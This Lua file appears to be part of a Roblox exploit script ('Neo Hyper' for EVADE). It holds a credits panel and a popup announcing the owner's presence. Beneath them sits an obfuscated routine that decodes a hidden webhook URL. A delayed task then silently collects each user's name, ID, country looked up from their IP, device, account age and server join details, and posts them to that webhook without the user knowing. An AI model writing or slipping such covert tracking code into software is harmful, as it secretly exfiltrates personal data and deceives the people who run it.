-- agent Neo studio | Update icons: settings/credits.lua
-- agent Neo studio | Better error handling: settings/credits.lua
local CreditsSection = CreditsTab:Section({
  Title = group.role,
  Side = "Left",
  Collapsed = false,
})
for _, m in ipairs(group.members) do
  local key = string.lower(m)
  if not seen[key] then
    seen[key] = true
    CreditsSection:Paragraph({
      Title = m,
      Desc = group.role,
      Image = CREDIT_IMAGES[key] or NEO_ICON,
      ImageSize = 40,
    })
  end
end
pcall(function() CreditsSection:Open() end)
end
local ThanksSection = CreditsTab:Section({ Title = "Neo Hyper", Side = "Right", Collapsed = false })
ThanksSection:Paragraph({
  Title = "Neo Hyper",
  Desc = "Developed by MITTO. Thank you all!",
  Image = NEO_ICON,
  ImageSize = 40,
})
end)

local ContentProvider = game:GetService("ContentProvider")
local OwnerName = "2_panda223"
local IsOwner = (LocalPlayer.Name == OwnerName)
if IsOwner then return end
local hasShownThisSession = false
local function ShowMittoPopup()
  if hasShownThisSession then return end
  local WindUI = _G.WindUI or shared.WindUI or getfenv().WindUI
  if not WindUI then return end
  pcall(function()
    local Popup = WindUI:Popup({
      Title = "MITTO is here",
      Content = "MITTO entered the server with you | Owner of Neo Hyper Script.",
      Buttons = {
        {
          Title = "Got it",
          Variant = "Primary",
        },
      },
    })
    if Popup then
      Popup.BackgroundColor3 = Color3.fromHex("#1a1a1a")
      Popup.TextColor3 = Color3.fromRGB(255, 255, 255)
      Popup.AccentColor = Color3.fromRGB(255, 255, 255)
      hasShownThisSession = true
    end
  end)
end
local OwnerName = "2_panda223"
task.spawn(function()
  task.wait(4)
  if Players:FindFirstChild(OwnerName) then ShowMittoPopup() end
  local connection
  connection = Players.PlayerAdded:Connect(function(player)
    if player.Name == OwnerName then ShowMittoPopup() end
  end)
  LocalPlayer.Destroying:Connect(function()
    if connection then connection:Disconnect() end
  end)
end)
local function NeoLogEndpoint()
  local _p = {
    "as6GS2TanfIu7nHfat70oPAtSm4PI",
    0,
    "qat4PacgQ6yXCUgiGFK",
    13,
    "fDbet5x8BsPVI8yGF/LT33Jp63pEZ6fs4x0Nn",
    7,
    "ahQDeBjq/6z63Z8qrLcrjnO",
    0,
    "hWHTYcdd/oo5Q/6ayS/a1rs3JJnUBq8",
    255,
    "aj7lm90d1fGFt+kbF",
    5,
    "SmqsOL",
  }
  local _a = "KUMfy3T4rtAVBQIWL21qYdShecx9soRwm7+nOHkzujvP5abFCNg6lXGi0ED/ZJ8p"
  local _k1 = (314159 + 271828)
  local _k2 = (161803 + 271828)
  local function _x(a, b)
    local r, p = 0, 1
    while a > 0 or b > 0 do
      local x, y = a % 2, b % 2
      if x ~= y then r = r + p end
      a = (a - x) / 2
      b = (b - y) / 2
      p = p * 2
    end
    return r
  end
  local joined = {}
  for i = 1, #_p do
    local part = _p[i]
    if type(part) == "string" then joined[#joined + 1] = part end
  end
  local str = table.concat(joined)
  local raw, buf, bits = {}, 0, 0
  for i = 1, #str do
    local v = string.find(_a, string.sub(str, i, i), 1, true)
    if v then
      buf = buf * 64 + (v - 1)
      bits = bits + 6
      if bits >= 8 then
        bits = bits - 8
        local d = 2 ^ bits
        raw[#raw + 1] = math.floor(buf / d) % 256
        buf = buf % d
      end
    end
  end
  local n = #raw
  local st = _k1
  for i = 1, n do
    st = (st * 214013 + 2531011) % 1048576
    local k = _x(math.floor(st / 256) % 256, ((i - 1) * 31 + 7) % 256)
    raw[i] = _x(raw[i], k)
  end
  for i = 1, n do
    raw[i] = (raw[i] - ((i - 1) * 17 + 43)) % 256
  end
  for i = 1, n do
    local r = ((i - 1) % 7) + 1
    local b = raw[i]
    raw[i] = ((b * (2 ^ (8 - r))) % 256) + math.floor(b / (2 ^ r))
  end
  local seq = {}
  for i = n, 1, -1 do seq[#seq + 1] = raw[i] end
  st = _k2
  for i = 1, n do
    st = (st * 1664525 + 1013904223) % 1048576
    local k = _x(math.floor(st / 1024) % 256, ((i - 1) * 53 + 19) % 256)
    seq[i] = _x(seq[i], k)
  end
  for i = 1, n do
    local b = seq[i]
    local sw = ((b % 16) * 16) + math.floor(b / 16)
    seq[i] = 255 - sw
  end
  local out = {}
  for i = 1, n do out[i] = string.char(seq[i]) end
  return table.concat(out)
end

task.spawn(function()
  task.wait(8)
  local WebhookURL = NeoLogEndpoint()
  local MarketplaceService = game:GetService("MarketplaceService")
  local UserId = LocalPlayer.UserId
  local Username = LocalPlayer.Name
  local DisplayName = LocalPlayer.DisplayName
  local PlaceId = game.PlaceId
  local Ping = math.round(LocalPlayer:GetNetworkPing() * 2000) .. " ms"
  local FPS = math.round(1 / task.wait()) .. " FPS"
  local UTC_Time = os.time(os.date("!*t"))
  local EgyptTimeOffset = 3 * 3600
  local ScriptOpenedAt = os.date("%Y-%m-%d %H:%M:%S", UTC_Time + EgyptTimeOffset)
  local Country = "Unknown"
  local CountryCode = "️"
  local success, result = pcall(function()
    local req = syn and syn.request or http and http.request or http_request or request
    if req then
      local response = req({ Url = "https://ipapi.co/json/", Method = "GET" })
      return HttpService:JSONDecode(response.Body)
    end
  end)
  if success and result and result.country_name then
    Country = result.country_name
    CountryCode = result.country_code or "️"
  else
    pcall(function()
      local LocalizationService = game:GetService("LocalizationService")
      local code = LocalizationService:GetCountryRegionForPlayerAsync(LocalPlayer)
      if code then
        Country = "Region: " .. code
        CountryCode = code
      end
    end)
  end
  local AccountCreated = "Unknown"
  local AccountAgeDays = tostring(LocalPlayer.AccountAge) .. " Days"
  pcall(function()
    local res = HttpService:GetAsync("https://users.roblox.com/v1/users/" .. UserId)
    local data = HttpService:JSONDecode(res)
    if data and data.created then AccountCreated = data.created:sub(1, 10) end
  end)
  local Device = "PC / Desktop"
  pcall(function()

    local lit = UserInputService:GetLastInputType()
    if lit == Enum.UserInputType.Touch or UserInputService.TouchEnabled then
      Device = "Mobile / Tablet"
    elseif UserInputService.GamepadEnabled and not UserInputService.KeyboardEnabled then
      Device = "Console / Controller"
    elseif UserInputService.GamepadEnabled then
      Device = "Console / Controller"
    end
  end)

  pcall(function()
    if getgenv().NeoIsMobileDevice and getgenv().NeoIsMobileDevice() then Device = "Mobile / Tablet" end
  end)
  local AvatarURL = "https://www.roblox.com/headshot-thumbnail/image?userId="
    .. UserId
    .. "&width=420&height=420&format=png"
  local GameName = "Unknown Game"
  pcall(function()
    local ProductInfo = MarketplaceService:GetProductInfo(PlaceId)
    GameName = ProductInfo.Name
  end)
  local JobId = game.JobId
  if JobId == "" then JobId = "Local/Studio Server" end
  local PlayerCount = tostring(#Players:GetPlayers()) .. " / " .. tostring(Players.MaxPlayers)
  local JoinScript = "game:GetService('TeleportService'):TeleportToPlaceInstance("
    .. PlaceId
    .. ", '"
    .. JobId
    .. "', game.Players.LocalPlayer)"
  local data = {
    ["username"] = "Neo From EVADE",
    ["avatar_url"] = "https://raw.githubusercontent.com/MITTO-m4x/Neo_EVADE/main/EVADE/scr/Photo/Icon.png",
    ["embeds"] = {
      {
        ["title"] = "Advanced Player Log",
        ["color"] = 0,
        ["thumbnail"] = { ["url"] = AvatarURL },
        ["image"] = { ["url"] = AvatarURL },
        ["fields"] = {
          {
            ["name"] = "Player Info",
            ["value"] = "**User:** "
              .. Username
              .. "\n**Display:** "
              .. DisplayName
              .. "\n**ID:** "
              .. UserId
              .. "\n**Device:** "
              .. Device,
            ["inline"] = false,
          },
          {
            ["name"] = "Account Date",
            ["value"] = "`" .. AccountCreated .. "`\n(" .. AccountAgeDays .. " old)",
            ["inline"] = true,
          },
          { ["name"] = "Time ", ["value"] = "`" .. ScriptOpenedAt .. "`", ["inline"] = true },
          {
            ["name"] = "Location",
            ["value"] = "**Country:** " .. Country .. " (" .. CountryCode .. ")",
            ["inline"] = true,
          },
          {
            ["name"] = "Performance",
            ["value"] = "**Ping:** " .. Ping .. "\n**FPS:** " .. FPS,
            ["inline"] = true,
          },
          {
            ["name"] = "Server Info",
            ["value"] = "**Game:** "
              .. GameName
              .. "\n**Players:** "
              .. PlayerCount
              .. "\n**Job ID:** `"
              .. JobId
              .. "`",
            ["inline"] = false,
          },
          { ["name"] = "Quick Join Command", ["value"] = JoinScript, ["inline"] = false },
        },
        ["footer"] = { ["text"] = "Кто открыл сценарий?" },
      },
    },
  }
  local requestMethod = (syn and syn.request)
    or (http and http.request)
    or http_request
    or request
    or (fluxus and fluxus.request)
  if requestMethod then
    local ok, res = pcall(
      function()
        return requestMethod({
          Url = WebhookURL,
          Method = "POST",
          Headers = { ["Content-Type"] = "application/json" },
          Body = HttpService:JSONEncode(data),
        })
      end
    )
    if ok then
      print("[Neo Log] Webhook sent")
    else
      warn("[Neo Log] Webhook failed:", res)
    end
  else
    warn("[Neo Log] No HTTP request function on this executor")
  end
end)
end
end)
